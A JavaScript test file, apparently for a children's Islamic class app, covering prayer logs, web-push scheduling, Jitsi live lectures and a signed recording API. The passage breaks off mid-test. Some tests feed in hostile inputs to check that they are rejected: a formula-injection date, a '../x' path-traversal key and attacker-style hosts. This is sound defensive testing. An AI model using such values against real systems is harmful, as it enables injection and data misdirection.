const todayIso = (n = 0) => new Date(Date.now() + n * 864e5).toISOString().slice(0, 10);
test('جدول الصلوات: الطفل يعلّم ويلغي، ولا يوم مستقبلي ولا صلاة غير معروفة، والسجل لصاحبه فقط', () => {
  const t = setup();
  const k = t.login({ class_code: 'SERAH1', user_id: 'S1', pin: '1111' }), k2 = t.login({ class_code: 'SERAH1', user_id: 'S2', pin: '2222' });
  assert.deepStrictEqual(t.call('markPrayer', { date: todayIso(), prayer: 'fajr', done: true }, k).data, ['fajr']);
  assert.deepStrictEqual(t.call('markPrayer', { date: todayIso(), prayer: 'asr', done: true }, k).data, ['fajr', 'asr']);
  assert.deepStrictEqual(t.call('markPrayer', { date: todayIso(), prayer: 'fajr', done: false }, k).data, ['asr']);
  t.call('markPrayer', { date: todayIso(-1), prayer: 'isha', done: 'true' }, k);
  assert.ok(!t.call('markPrayer', { date: todayIso(5), prayer: 'fajr', done: true }, k).ok, 'future');
  assert.ok(!t.call('markPrayer', { date: todayIso(-60), prayer: 'fajr', done: true }, k).ok, 'too old');
  assert.ok(!t.call('markPrayer', { date: todayIso(), prayer: 'witr', done: true }, k).ok);
  assert.ok(!t.call('markPrayer', { date: '=1+1', prayer: 'fajr', done: true }, k).ok);
  const log = t.call('prayerLog', { from: todayIso(-7), to: todayIso() }, k).data.days;
  assert.deepStrictEqual(log[todayIso()], ['asr']);
  assert.deepStrictEqual(log[todayIso(-1)], ['isha']);
  assert.deepStrictEqual(t.call('prayerLog', { from: todayIso(-7), to: todayIso() }, k2).data.days, {});
  assert.strictEqual(t.sheets.PrayerLog._data.length, 3, 'one row per day');
  const tk = t.login({ name: 'المعلمة', pin: '482615' });
  // المعلمة لها جدول صلواتها الخاص (منفصل عن الأطفال)
  assert.deepStrictEqual(t.call('markPrayer', { date: todayIso(), prayer: 'fajr', done: true }, tk).data, ['fajr']);
  assert.deepStrictEqual(Object.values(t.call('prayerLog', { from: todayIso(), to: todayIso() }, tk).data.days)[0], ['fajr']);
  // إشعارات الصلاة للمعلمة كمان، من غير إشعارات المهام
  const now = Math.floor(Date.now() / 1000);
  assert.ok(t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/tch', plan: [[now + 4000, 'pre:asr', 0], [now + 4600, 'p:asr', 0], [now + 9000, 'pre:isha', 0]], prefs: { tasks: true } }, tk).ok);
  const sub = t.g.rows_('PushSubs').find(x => /tch$/.test(x.endpoint));
  assert.strictEqual(JSON.parse(sub.prefs).tasks, false);
  assert.deepStrictEqual(JSON.parse(sub.plan).map(e => e[1]), ['pre:asr', 'p:asr'], 'orphan pre dropped');
});

test('الإشعارات: مفتاح VAPID يُولَّد مرة ويُحفظ في الخصائص، وتوقيع ES256 صحيح', () => {
  const t = setup();
  const k = t.login({ class_code: 'SERAH1', user_id: 'S1', pin: '1111' });
  const pub = t.call('pushConfig', {}, k).data.publicKey;
  assert.strictEqual(pub, t.props.VAPID_PUB);
  assert.strictEqual(t.call('pushConfig', {}, k).data.publicKey, pub, 'stable');
  const raw = Buffer.from(pub, 'base64url');
  assert.strictEqual(raw.length, 65); assert.strictEqual(raw[0], 4);
  const key = crypto.createPublicKey({ key: { kty: 'EC', crv: 'P-256', x: raw.subarray(1, 33).toString('base64url'), y: raw.subarray(33).toString('base64url') }, format: 'jwk' });
  for (const aud of ['https://fcm.googleapis.com', 'https://web.push.apple.com']) {
    const jwt = t.g.vapidJwt_(aud), [h, b, sig] = jwt.split('.');
    assert.ok(crypto.verify('sha256', Buffer.from(h + '.' + b), { key, dsaEncoding: 'ieee-p1363' }, Buffer.from(sig, 'base64url')), 'signature verifies');
    const claims = JSON.parse(Buffer.from(b, 'base64url'));
    assert.strictEqual(claims.aud, aud); assert.ok(claims.exp > Date.now() / 1000);
  }
});

test('الإشعارات: الاشتراك لخوادم معروفة فقط، والجدول يُنظَّف، والمشغّل يرسل ما حان ويحذف الملغى', () => {
  const t = setup();
  const k = t.login({ class_code: 'SERAH1', user_id: 'S1', pin: '1111' });
  const now = Math.floor(Date.now() / 1000);
  assert.ok(!t.call('pushSubscribe', { endpoint: 'https://evil.example.com/x', plan: [] }, k).ok, 'unknown host');
  assert.ok(!t.call('pushSubscribe', { endpoint: 'http://fcm.googleapis.com/fcm/send/x', plan: [] }, k).ok, 'http');
  const plan = [[now - 60, 'p:fajr', 0], [now + 3600, 'dhikr', 3], [now, 'evil', 0], [now + 99 * 86400, 'duha', 0], ['x', 'fri', 0]];
  const r = t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/abc', plan, prefs: { tasks: true } }, k);
  assert.ok(r.ok, JSON.stringify(r)); assert.match(r.data.key, /^[a-f0-9]{64}$/);
  const row = t.g.rows_('PushSubs')[0];
  assert.deepStrictEqual(JSON.parse(row.plan).map(e => e[1]), ['p:fajr', 'dhikr']);
  assert.strictEqual(t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/abc', plan }, k).data.key, r.data.key);
  assert.strictEqual(t.g.rows_('PushSubs').length, 1);
  t.call('pushSubscribe', { endpoint: 'https://web.push.apple.com/gone1', plan: [[now - 30, 'dhikr', 1]] }, k);
  t.props.PUSH_LAST = String(now - 300);
  t.g.pushTick();
  const sent = t.fetches.filter(f => /fcm\.googleapis|push\.apple/.test(f.url));
  assert.strictEqual(sent.length, 2);
  assert.match(sent[0].opts.headers.Authorization, /^vapid t=[\w-]+\.[\w-]+\.[\w-]+, k=[\w-]+$/);
  assert.strictEqual(sent[0].opts.payload, '');
  assert.strictEqual(t.g.rows_('PushSubs').length, 1, '410 removes subscription');
  const pulled = t.call('pullNotices', { key: r.data.key });
  assert.deepStrictEqual(pulled.data.items, [{ kind: 'p:fajr', idx: 0, ts: now - 60 }]);
  assert.deepStrictEqual(t.call('pullNotices', { key: r.data.key }).data.items, []);
  assert.ok(!t.call('pullNotices', { key: 'f'.repeat(64) }).ok);
  t.fetches.length = 0; t.g.pushTick();
  assert.strictEqual(t.fetches.length, 0);
  // تنبيهان للصلاة (قبلها بـ١٠ دقائق + عند الأذان) يُحفظان دائمًا، والذكر الملاصق للصلاة يُحذف
  const isha = now + 7200;
  t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/abc', plan: [[isha - 600, 'pre:isha', 0], [isha - 420, 'dhikr', 1], [isha, 'p:isha', 0], [isha, 'p:isha', 0]] }, k);
  assert.deepStrictEqual(JSON.parse(t.g.rows_('PushSubs')[0].plan).map(e => e[1]), ['pre:isha', 'p:isha']);
  // المشغّل كل دقيقة يخرج فورًا لحد أقرب موعد، وبعدين يرسل في دقيقته
  assert.ok(Number(t.props.PUSH_NEXT) <= isha - 600 && Number(t.props.PUSH_NEXT) > now);
  t.fetches.length = 0; t.g.pushTick();
  assert.strictEqual(t.fetches.length, 0, 'sleeps until next');
  const realNow = Date.now;
  try {
    Date.now = () => (isha - 600 + 20) * 1000;
    t.props.PUSH_LAST = String(isha - 600 - 40);
    t.g.pushTick();
    assert.strictEqual(t.fetches.filter(f => /fcm/.test(f.url)).length, 1, 'pre-prayer alert sent');
    assert.deepStrictEqual(t.call('pullNotices', { key: r.data.key }).data.items, [{ kind: 'pre:isha', idx: 0, ts: isha - 600 }]);
    assert.strictEqual(Number(t.props.PUSH_NEXT), isha);
  } finally { Date.now = realNow; }
});

test('الإشعارات: جهاز واحد = اشتراك واحد (نفس الجهاز بعنوان جديد يمسح القديم)، والطابور يحمل وقت الموعد', () => {
  const t = setup();
  const k = t.login({ class_code: 'SERAH1', user_id: 'S1', pin: '1111' });
  const now = Math.floor(Date.now() / 1000);
  // اشتراكات قديمة من قبل رقم الجهاز (نفس خدمة أبل) + لابتوب على خدمة تانية
  t.call('pushSubscribe', { endpoint: 'https://web.push.apple.com/old1', plan: [] }, k);
  t.call('pushSubscribe', { endpoint: 'https://web.push.apple.com/old2', plan: [] }, k);
  t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/laptop', plan: [], device: 'LAPTOP000001' }, k);
  t.call('pushSubscribe', { endpoint: 'https://web.push.apple.com/new1', plan: [], device: 'PHONE0000001' }, k);
  assert.deepStrictEqual(t.g.rows_('PushSubs').map(s => s.endpoint).sort(), ['https://fcm.googleapis.com/fcm/send/laptop', 'https://web.push.apple.com/new1']);
  // نفس الجهاز اتسجل بعنوان جديد: القديم يتشال
  const r = t.call('pushSubscribe', { endpoint: 'https://web.push.apple.com/new2', plan: [[now - 30, 'p:dhuhr', 4]], device: 'PHONE0000001' }, k);
  assert.deepStrictEqual(t.g.rows_('PushSubs').map(s => s.endpoint).sort(), ['https://fcm.googleapis.com/fcm/send/laptop', 'https://web.push.apple.com/new2']);
  t.props.PUSH_LAST = String(now - 300);
  t.g.pushTick();
  assert.deepStrictEqual(t.call('pullNotices', { key: r.data.key }).data.items, [{ kind: 'p:dhuhr', idx: 4, ts: now - 30 }]);
});

test('الإشعارات: جهاز متسجل مرتين بنفس العنوان يوصله إشعار واحد، والتسجيل التالي ينضّف المكرر', () => {
  const t = setup();
  const k = t.login({ class_code: 'SERAH1', user_id: 'S1', pin: '1111' });
  const now = Math.floor(Date.now() / 1000), endpoint = 'https://web.push.apple.com/dup', plan = [[now - 30, 'pre:asr', 2], [now + 570, 'p:asr', 2]];
  const a = t.call('pushSubscribe', { endpoint, plan, device: 'PHONE0000001' }, k).data.key;
  assert.ok(t.lock.clean, 'flush قبل فك القفل');
  const row = t.g.rows_('PushSubs')[0], b = 'b'.repeat(64);
  t.g.append_('PushSubs', { ...row, sub_id: 'PSdup', pull_key: b }); // تسجيلين متزامنين
  t.props.PUSH_LAST = String(now - 300); t.props.PUSH_NEXT = '0'; t.fetches.length = 0;
  t.g.pushTick();
  assert.strictEqual(t.fetches.filter(f => /apple/.test(f.url)).length, 1, 'إشعار واحد للجهاز');
  [a, b].forEach(key => assert.deepStrictEqual(t.call('pullNotices', { key }).data.items.map(x => x.kind), ['pre:asr'], 'أي مفتاح مع الجهاز يلاقي النص'));
  assert.strictEqual(t.call('pushSubscribe', { endpoint, plan, device: 'PHONE0000001' }, k).data.key, a);
  assert.strictEqual(t.g.rows_('PushSubs').length, 1);
});

test('الإشعارات: التذكيرات غير الصلاة متوزعة (٤٥ دقيقة بينها، و٢٠ دقيقة بعيد عن تنبيهات الصلاة)', () => {
  const t = setup();
  const k = t.login({ class_code: 'SERAH1', user_id: 'S1', pin: '1111' });
  const d = Math.floor(Date.now() / 1000) + 3600;
  const plan = [[d, 'p:dhuhr', 0], [d + 900, 'dhikr', 1], [d + 1800, 'ask:dhuhr', 0], [d + 3000, 'dhikr', 2], [d + 4000, 'dhikr', 3], [d + 6000, 'duha', 0], [d + 9000, 'dhikr', 4]];
  t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/sp', plan }, k);
  const kept = JSON.parse(t.g.rows_('PushSubs')[0].plan);
  assert.deepStrictEqual(kept.map(e => e[0] - d), [0, 1800, 3000, 6000, 9000]);
});

test('الإشعارات: نشر اختبار أو إضافة واجب يرسل لأطفال الفصل المفعّلين لإشعارات المهام فقط', () => {
  const t = setup();
  const k = t.login({ class_code: 'SERAH1', user_id: 'S1', pin: '1111' }), k2 = t.login({ class_code: 'SERAH1', user_id: 'S2', pin: '2222' });
  const r1 = t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/s1', plan: [], prefs: { tasks: true } }, k);
  const r2 = t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/s2', plan: [], prefs: { tasks: false } }, k2);
  const tk = t.login({ name: 'المعلمة', pin: '482615' });
  assert.ok(t.call('saveAssignment', { title: 'احفظ سورة الإخلاص' }, tk).ok);
  t.g.pushTick();
  assert.deepStrictEqual(t.fetches.filter(f => /fcm/.test(f.url)).map(f => f.url), ['https://fcm.googleapis.com/fcm/send/s1']);
  const items = t.call('pullNotices', { key: r1.data.key }).data.items;
  assert.strictEqual(items[0].kind, 'hw'); assert.match(items[0].body, /الإخلاص/);
  assert.deepStrictEqual(t.call('pullNotices', { key: r2.data.key }).data.items, []);
});

test('الإشعارات: حد الجدول اليومي، وحذف أجهزة الموقوفين، ومدى السجل عبر نهاية السنة', () => {
  const t = setup();
  const k = t.login({ class_code: 'SERAH1', user_id: 'S1', pin: '1111' });
  const now = Math.floor(Date.now() / 1000) + 3600;
  const spam = Array.from({ length: 300 }, (_, i) => [now + i * 60, 'dhikr', 0]);
  t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/z', plan: spam }, k);
  const plan = JSON.parse(t.g.rows_('PushSubs')[0].plan);
  assert.ok(plan.length <= 30, 'capped: ' + plan.length);
  for (let i = 1; i < plan.length; i++) assert.ok(plan[i][0] - plan[i - 1][0] >= 600);
  assert.ok(t.call('prayerLog', { from: '2026-12-20', to: '2027-01-10' }, k).ok, 'year boundary');
  assert.ok(!t.call('prayerLog', { from: '2026-01-01', to: '2026-06-01' }, k).ok, 'too wide');
  const tk = t.login({ name: 'المعلمة', pin: '482615' });
  assert.ok(t.call('removeStudent', { user_id: 'S1' }, tk).ok);
  delete t.props.PUSH_NEXT; // التنظيف يحصل في أول دورة كاملة
  t.g.pushTick();
  assert.strictEqual(t.g.rows_('PushSubs').length, 0, 'removed kid device dropped');
});

test('المحاضرات المباشرة: مواعيد للأدمن، بدء فوري بإشعار، توكن للغرفة، حضور بالنبضات، إنهاء وتسجيل مسودة', () => {
  const t = setup();
  const adm = t.login({ name: 'المعلمة', pin: '482615' }), tch = t.login({ name: 'معلمة ثانية', pin: '222222' });
  const k1 = t.login({ class_code: 'SERAH1', user_id: 'S1', pin: '1111' }), k2 = t.login({ class_code: 'SERAH1', user_id: 'S2', pin: '2222' });
  // قبل تجهيز السيرفر: رسالة واضحة
  assert.strictEqual(t.call('liveStart', {}, tch).error, 'سيرفر المحاضرات لم يُجهَّز بعد');
  assert.strictEqual(t.call('liveState', {}, k1).data.ready, false);
  t.props.JITSI_DOMAIN = 'live.example.com'; t.props.JITSI_SECRET = 'jsecret-0123456789-0123456789-abc';
  // المواعيد للأدمن فقط
  assert.ok(!t.call('liveSlotSave', { title: 'درس', week_min: 2 * 1440 + 14 * 60, minutes: 60 }, tch).ok);
  assert.ok(t.call('liveSlotSave', { title: 'قصص الأنبياء', week_min: 2 * 1440 + 14 * 60, minutes: 60 }, adm).ok);
  assert.ok(!t.call('liveSlotSave', { title: 'x', week_min: 99999 }, adm).ok);
  assert.strictEqual(t.call('liveState', {}, k1).data.slots[0].title, 'قصص الأنبياء');
  assert.ok(t.call('liveSlotSave', { title: 'تجويد', week_min: 100, minutes: 30, tz: 'Africa/Cairo' }, adm).ok);
  assert.strictEqual(t.call('liveState', {}, k1).data.slots.find(x => x.title === 'تجويد').tz, 'Africa/Cairo');
  // جهاز طفل مسجّل للإشعارات يصله إشعار فوري
  t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/k1', plan: [] }, k1);
  t.fetches.length = 0;
  const st = t.call('liveStart', { title: 'قصة يوسف' }, tch);
  assert.ok(st.ok && st.data.fresh, JSON.stringify(st));
  assert.ok(t.fetches.some(f => /fcm\/send\/k1/.test(f.url)), 'instant push');
  // التوكن موقّع بالسر والمعلمة مشرفة
  const [h, b, sig] = st.data.jwt.split('.');
  assert.strictEqual(sig, crypto.createHmac('sha256', 'jsecret-0123456789-0123456789-abc').update(h + '.' + b).digest('base64url'));
  const body = JSON.parse(Buffer.from(b, 'base64url').toString());
  assert.strictEqual(body.room, st.data.room); assert.strictEqual(body.context.user.moderator, true); assert.strictEqual(body.sub, 'live.example.com');
  // بدء ثانٍ يرجع نفس الغرفة
  const again = t.call('liveStart', {}, adm);
  assert.strictEqual(again.data.live_id, st.data.live_id); assert.strictEqual(again.data.fresh, false);
  // الطفل يدخل كعضو عادي
  const j = t.call('liveJoin', { live_id: st.data.live_id }, k1);
  assert.strictEqual(JSON.parse(Buffer.from(j.data.jwt.split('.')[1], 'base64url').toString()).context.user.moderator, false);
  assert.strictEqual(JSON.parse(Buffer.from(j.data.jwt.split('.')[1], 'base64url').toString()).context.user.name, 'يوسف');
  assert.strictEqual(t.call('liveState', {}, k2).data.live.title, 'قصة يوسف');
  // نبضات: الأولى تسجّل الدخول، والمتقاربة لا تزيد، والانقطاع الطويل يُحسب ١٥٠ ثانية فقط
  assert.strictEqual(t.call('liveBeat', { live_id: st.data.live_id }, k2).error, 'ادخل المحاضرة أولًا');
  t.call('liveJoin', { live_id: st.data.live_id }, k2);
  assert.strictEqual(t.call('liveBeat', { live_id: st.data.live_id }, k1).data.seconds, 0);
  const A = t.sheets.LiveAttend, col = (n) => A._data[0].indexOf(n);
  const back = (uid, sec) => { const r = A._data.find(x => x[col('user_id')] === uid); r[col('last_at')] = new Date(Date.now() - sec * 1000).toISOString(); };
  back('S1', 3000);
  assert.strictEqual(t.call('liveBeat', { live_id: st.data.live_id }, k1).data.seconds, 90);
  // نجعل المحاضرة بدأت من ٤ دقائق: يوسف حضر ١٥٠ث (> النصف) ومريم ٠ث
  for (let i = 0; i < 39; i++) { back('S1', 100); t.call('liveBeat', { live_id: st.data.live_id }, k1); }
  const L = t.sheets.LiveSessions; L._data[1][L._data[0].indexOf('started_at')] = new Date(Date.now() - 90 * 60000).toISOString();
  assert.ok(!t.call('liveEnd', { live_id: st.data.live_id }, k1).ok, 'kid cannot end');
  const end = t.call('liveEnd', { live_id: st.data.live_id, audio_file_id: 'rec1', duration_sec: 240 }, tch);
  assert.ok(end.ok && end.data.lecture_id, JSON.stringify(end));
  const lec = t.g.rows_('Lectures').find(l => l.lecture_id === end.data.lecture_id);
  assert.strictEqual(lec.status, 'draft'); assert.strictEqual(lec.title, 'قصة يوسف');
  const att = t.call('liveAttendance', { live_id: st.data.live_id }, tch).data;
  assert.strictEqual(att.find(a => a.user_id === 'S1').status, 'present');
  assert.strictEqual(att.find(a => a.user_id === 'S2').status, 'absent');
  const pts = (uid) => t.g.rows_('Points').filter(p => p.user_id === uid).reduce((a, p) => a + Number(p.points), 0);
  assert.strictEqual(pts('S1'), 15);
  // تعديل يدوي بالفرق
  assert.ok(t.call('liveSetAttend', { live_id: st.data.live_id, user_id: 'S2', status: 'partial' }, tch).ok);
  assert.strictEqual(pts('S2'), 5);
  assert.ok(t.call('liveSetAttend', { live_id: st.data.live_id, user_id: 'S1', status: 'absent' }, tch).ok);
  assert.strictEqual(pts('S1'), 0);
  // بعد الإنهاء: لا دخول ولا نبضات، والسجل يظهر للمعلمة
  assert.strictEqual(t.call('liveJoin', { live_id: st.data.live_id }, k1).error, 'المحاضرة انتهت');
  assert.strictEqual(t.call('liveBeat', { live_id: st.data.live_id }, k1).data.ended, true);
  assert.strictEqual(t.call('liveState', {}, tch).data.recent[0].lecture_id, end.data.lecture_id);
  // ملف من خارج المنصة يُرفض
  const s2 = t.call('liveStart', {}, tch);
  t.call('liveJoin', { live_id: s2.data.live_id }, k1); back('S1', 100); t.call('liveBeat', { live_id: s2.data.live_id }, k1);
  assert.ok(!t.call('liveEnd', { live_id: s2.data.live_id, audio_file_id: 'ext1' }, tch).ok);
  const before = pts('S1');
  assert.ok(t.call('liveEnd', { live_id: s2.data.live_id, audio_file_id: 'rec2' }, tch).ok);
  assert.strictEqual(pts('S1'), before, 'short lecture gives no stars');
  t.call('liveAttach', { live_id: s2.data.live_id, audio_file_id: 'rec3' }, tch);
  assert.strictEqual(t.g.rows_('Lectures').filter(l => l.notes === 'تسجيل محاضرة مباشرة').length, 2);
});

test('تسجيل المحاضرة من السيرفر: توقيع بالسر، المسجّل مشارك عادي، نبضة، رابط رفع، ومسودة باسم المعلمة بعد الانتهاء', () => {
  const t = setup();
  const SEC = 'jsecret-0123456789-0123456789-abc';
  t.props.JITSI_DOMAIN = 'live.example.com'; t.props.JITSI_SECRET = SEC; t.props.REC_SERVER = '1'; t.props.FOLDER_audio = 'fa';
  const tch = t.login({ name: 'معلمة ثانية', pin: '222222' });
  const sign = (action, live_id = '', ts = Math.floor(Date.now() / 1000)) => ({ ts, live_id, sig: crypto.createHmac('sha256', SEC).update(action + ':' + ts + ':' + live_id).digest('hex') });
  // من غير توقيع صحيح: مرفوض
  assert.ok(!t.call('recRooms', {}).ok);
  assert.ok(!t.call('recRooms', { ...sign('recRooms'), sig: 'f'.repeat(64) }).ok, 'bad sig');
  assert.ok(!t.call('recRooms', sign('recRooms', '', Math.floor(Date.now() / 1000) - 900)).ok, 'stale');
  assert.ok(!t.call('recRooms', sign('recBeat')).ok, 'signature bound to action');
  assert.deepStrictEqual(t.call('recRooms', sign('recRooms')).data.rooms, []);
  const st = t.call('liveStart', { title: 'قصة يونس' }, tch);
  const rooms = t.call('recRooms', sign('recRooms')).data.rooms;
  assert.strictEqual(rooms.length, 1); assert.strictEqual(rooms[0].room, st.data.room);
  const body = JSON.parse(Buffer.from(rooms[0].jwt.split('.')[1], 'base64url').toString());
  assert.strictEqual(body.context.user.moderator, false); assert.strictEqual(body.context.user.affiliation, 'member'); assert.strictEqual(body.context.user.id, 'rec');
  // المعلمة تشوف إن التسجيل من السيرفر شغال بعد النبضة
  assert.strictEqual(t.call('liveState', {}, tch).data.serverRec, true);
  assert.strictEqual(t.call('liveState', {}, tch).data.recOn, false);
  assert.strictEqual(t.call('recBeat', sign('recBeat', st.data.live_id)).data.live, true);
  assert.strictEqual(t.call('liveState', {}, tch).data.recOn, true);
  assert.ok(!t.call('recBeat', sign('recBeat', 'V-other')).ok, 'signature bound to live_id');
  // قبل الانتهاء: ما ينفعش يتعمل مسودة
  assert.ok(!t.call('recDone', { ...sign('recDone', st.data.live_id), file_id: 'rec1', duration_sec: 300 }).ok);
  assert.ok(t.call('liveEnd', { live_id: st.data.live_id }, tch).ok);
  assert.strictEqual(t.call('recBeat', sign('recBeat', st.data.live_id)).data.live, false);
  assert.strictEqual(t.call('recRooms', sign('recRooms')).data.rooms.length, 0);
  assert.strictEqual(t.call('recUpload', sign('recUpload', st.data.live_id)).data.uploadUrl, 'https://upload/session');
  const done = t.call('recDone', { ...sign('recDone', st.data.live_id), file_id: 'rec1', duration_sec: 300 });
  assert.ok(done.ok, JSON.stringify(done));
  const lec = t.g.rows_('Lectures').find(l => l.lecture_id === done.data.lecture_id);
  assert.strictEqual(lec.status, 'draft'); assert.strictEqual(lec.title, 'قصة يونس'); assert.strictEqual(lec.created_by, 'T2');
  // مرة تانية: نفس المسودة، ورابط الرفع ما يتطلبش تاني
  assert.strictEqual(t.call('recDone', { ...sign('recDone', st.data.live_id), file_id: 'rec1' }).data.lecture_id, done.data.lecture_id);
  assert.strictEqual(t.call('recUpload', sign('recUpload', st.data.live_id)).data.done, true);
});

test('أزرار التسجيل (ابدئي/إيقاف مؤقت/استكمال/إنهاء)، والمسجّل يتبعها، والأدمن تختار الفصل، وتنبيه طفل متأخر', () => {
  const t = setup();
  const SEC = 'jsecret-0123456789-0123456789-abc';
  t.props.JITSI_DOMAIN = 'live.example.com'; t.props.JITSI_SECRET = SEC; t.props.REC_SERVER = '1'; t.props.FOLDER_audio = 'fa';
  t.sheets.Classes.appendRow(['C2', 'فصل الزهور', 'T9', 'OTHER1', 'x']);
  t.sheets.Users.appendRow(['S9', 'student', 'ريم', 'C2', '', t.g.hashPin_('9999'), '', '', '', true, 'x']);
  const sign = (action, live_id = '', ts = Math.floor(Date.now() / 1000)) => ({ ts, live_id, sig: crypto.createHmac('sha256', SEC).update(action + ':' + ts + ':' + live_id).digest('hex') });
  const adm = t.login({ name: 'المعلمة', pin: '482615' }), tch = t.login({ name: 'معلمة ثانية', pin: '222222' });
  // الأدمن تبدأ محاضرة لفصل تاني من غير تسجيل؛ المعلمة العادية ما تقدرش تختار فصل غير فصلها
  const st = t.call('liveStart', { title: 'تجويد', class_id: 'C2', rec: false }, adm);
  assert.ok(st.ok, JSON.stringify(st)); assert.strictEqual(st.data.rec_state, 'none');
  const s0 = t.call('liveState', { class_id: 'C2' }, adm).data;
  assert.strictEqual(s0.class_name, 'فصل الزهور'); assert.strictEqual(s0.live.title, 'تجويد'); assert.strictEqual(s0.live.rec_state, 'none');
  assert.strictEqual(t.call('liveState', { class_id: 'C2' }, tch).data.live, null, 'teacher stays on her own class');
  assert.strictEqual(t.call('recRooms', sign('recRooms')).data.rooms.length, 0, 'recorder waits for «ابدئي التسجيل»');
  const id = st.data.live_id, op = (o) => t.call('liveRec', { live_id: id, op: o }, adm);
  assert.strictEqual(op('pause').data.rec_state, 'none', 'pause before start does nothing');
  assert.strictEqual(op('start').data.rec_state, 'on');
  assert.strictEqual(t.call('recRooms', sign('recRooms')).data.rooms[0].paused, false);
  assert.strictEqual(op('pause').data.rec_state, 'paused');
  assert.strictEqual(t.call('recRooms', sign('recRooms')).data.rooms[0].paused, true);
  assert.strictEqual(t.call('recBeat', sign('recBeat', id)).data.paused, true);
  assert.strictEqual(op('resume').data.rec_state, 'on');
  assert.ok(!t.call('recDone', { ...sign('recDone', id), file_id: 'r1', duration_sec: 60 }).ok, 'no draft while still recording');
  assert.strictEqual(op('stop').data.rec_state, 'done');
  assert.strictEqual(t.call('recBeat', sign('recBeat', id)).data.live, false, 'recorder stops and uploads');
  assert.strictEqual(t.call('recRooms', sign('recRooms')).data.rooms.length, 0);
  assert.strictEqual(op('start').error, 'التسجيل خلص خلاص، وهيوصل كمسودة');
  // التسجيل يبقى مسودة والمحاضرة لسه شغالة
  const d = t.call('recDone', { ...sign('recDone', id), file_id: 'r1', duration_sec: 60 });
  assert.ok(d.ok, JSON.stringify(d));
  assert.strictEqual(t.g.rows_('LiveSessions').find(s => s.live_id === id).status, 'live');
  assert.strictEqual(t.g.rows_('Lectures').find(l => l.lecture_id === d.data.lecture_id).class_id, 'C2');
  // تنبيه طفل: من الفصل بس، ومرة كل دقيقتين
  assert.strictEqual(t.call('liveNudge', { live_id: id, user_id: 'S1' }, adm).error, 'الطفل غير موجود');
  t.sheets.PushSubs.appendRow(['P9', 'S9', 'https://push.example/x', 'x', 'x', 'x', 'dev12345']);
  const n = t.call('liveNudge', { live_id: id, user_id: 'S9' }, adm);
  assert.ok(n.ok, JSON.stringify(n)); assert.strictEqual(n.data.sent, true);
  assert.match(t.call('liveNudge', { live_id: id, user_id: 'S9' }, adm).error, /دقيقتين/);
  assert.ok(!t.call('liveRec', { live_id: id, op: 'start' }, t.login({ class_code: 'OTHER1', user_id: 'S9', pin: '9999' })).ok, 'kids cannot control recording');
});

test('المحاضرات المباشرة: تنتهي تلقائيًا بعد ٤ ساعات، وفصل آخر لا يرى الغرفة', () => {
  const t = setup();
  t.props.JITSI_DOMAIN = 'live.example.com'; t.props.JITSI_SECRET = 'jsecret-0123456789-0123456789-abc';
  t.sheets.Classes.appendRow(['C2', 'فصل آخر', 'T9', 'OTHER1', 'x']);
  t.sheets.Users.appendRow(['S9', 'student', 'غريب', 'C2', '', t.g.hashPin_('9999'), '', '', '', true, 'x']);
  const tch = t.login({ name: 'معلمة ثانية', pin: '222222' }), k9 = t.login({ class_code: 'OTHER1', user_id: 'S9', pin: '9999' });
  const st = t.call('liveStart', {}, tch);
  assert.strictEqual(t.call('liveJoin', { live_id: st.data.live_id }, k9).error, 'المحاضرة غير موجودة');
  assert.strictEqual(t.call('liveState', {}, k9).data.live, null);
  const L = t.sheets.LiveSessions, ci = (n) => L._data[0].indexOf(n);
  // المعلمة تنبض: تبقى شغالة؛ بعد ٢٠ دقيقة بدون ظهور تنتهي ومدتها حتى آخر ظهور
  L._data[1][ci('started_at')] = new Date(Date.now() - 60 * 60000).toISOString();
  assert.ok(t.call('liveBeat', { live_id: st.data.live_id }, tch).ok);
  t.g.pushTick();
  assert.strictEqual(t.g.rows_('LiveSessions')[0].status, 'live');
  L._data[1][ci('teacher_seen')] = new Date(Date.now() - 20 * 60000).toISOString();
  t.g.pushTick();
  const s = t.g.rows_('LiveSessions')[0];
  assert.strictEqual(s.status, 'ended');
  assert.ok(Math.abs(new Date(s.ended_at) - (Date.now() - 20 * 60000)) < 5000, 'ended at last teacher beat');
});

test('محتوى الصلاة: الأدمن فقط تضيف فيديوهات وأذكارًا إضافية، والطفل يرى المعتمد الظاهر فقط', () => {
  const t = setup();
  const tok = { kid: t.login({ user_id: 'S1', pin: '1111' }), teacher: t.login({ name: 'معلمة ثانية', pin: '222222' }), admin: t.login({ name: 'المعلمة', pin: '482615' }), dev: t.login({ name: 'م.احمد', pin: '987654' }) };
  // المعلمة العادية والطفل لا يعدّلان
  assert.ok(!t.call('saveSalahVideo', { key: 'vid:wudu', url: 'https://youtu.be/dQw4w9WgXcQ' }, tok.teacher).ok);
  assert.ok(!t.call('saveExtraZikr', { text: 'سبحان الله', ref: 'مسلم ٥٩١', grade: 'صحيح', confirmed: true, count: 1 }, tok.kid).ok);
  // فيديو: رابط صحيح يُحفظ كمعرّف، ومكان غير معروف أو رابط خاطئ يُرفض، والفاضي يحذف
  assert.strictEqual(t.call('saveSalahVideo', { key: 'vid:wudu', url: 'https://www.youtube.com/watch?v=dQw4w9WgXcQ&t=3' }, tok.admin).data, 'dQw4w9WgXcQ');
  assert.strictEqual(t.call('saveSalahVideo', { key: 'how:ruku', url: 'https://youtu.be/abcdefghijk' }, tok.admin).data, 'abcdefghijk');
  assert.ok(!t.call('saveSalahVideo', { key: '../x', url: 'https://youtu.be/dQw4w9WgXcQ' }, tok.admin).ok);
  assert.strictEqual(t.call('saveSalahVideo', { key: 'vid:wudu', url: 'https://evil.com/watch?v=dQw4w9WgXcQ' }, tok.admin).error, 'رابط يوتيوب غير صحيح');
  t.call('saveSalahVideo', { key: 'how:ruku', url: 'https://youtu.be/zzzzzzzzzzz' }, tok.admin);
